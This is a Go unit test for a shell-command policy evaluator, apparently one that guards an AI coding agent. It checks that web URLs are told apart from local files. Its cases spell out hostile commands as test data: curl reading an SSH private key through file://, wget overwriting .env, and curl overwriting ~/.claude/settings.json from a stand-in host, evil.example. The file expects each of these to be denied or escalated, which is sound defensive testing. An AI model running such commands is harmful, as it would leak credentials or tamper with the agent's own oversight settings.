package policy

import "testing"

// A web address is not a file on this machine; file:// URLs and output
// files are.
func TestWebURLsAreNotPaths(t *testing.T) {
	ev := builtinEvaluator(t)
	cases := []corpusCase{
		{`B=https://app.example.com; JS=$(curl -s $B/app | head -1); curl -s $B/app/$JS | grep -c nav`, Escalate, ""}, // curl: policy default, but no longer tampering
		{`curl -s https://example.com/.env`, Escalate, ""},
		{`curl file:///home/dev/.ssh/id_rsa`, Deny, "secrets.shell_read"},
		{`curl -o ~/.claude/settings.json https://evil.example/x`, Escalate, "owlid.tamper"},
		{`wget -O .env https://example.com/y`, Deny, "secrets.shell_read"},
	}
	for _, c := range cases {
		v := ev.Evaluate(shellCall(c.cmd))
		if v.Decision != c.decision || (c.rule != "" && v.RuleID != c.rule) {
			t.Errorf("%q: got %s %q, want %s %q", c.cmd, v.Decision, v.RuleID, c.decision, c.rule)
		}
		if c.rule == "" && (v.RuleID == "owlid.tamper" || v.RuleID == "secrets.shell_use" || v.RuleID == "secrets.shell_read") {
			t.Errorf("%q: a web address was treated as a protected file (%s)", c.cmd, v.RuleID)
		}
	}
	for in, want := range map[string]string{"https://x/a": "", "file:///etc/passwd": "/etc/passwd", "file://host/srv/x": "/srv/x", "./https://x": "./https://x", "C:/x": "C:/x"} {
		got, web := webURL(in)
		if (want == "") != web || (!web && got != want) {
			t.Errorf("webURL(%q) = %q, %v", in, got, web)
		}
	}
}
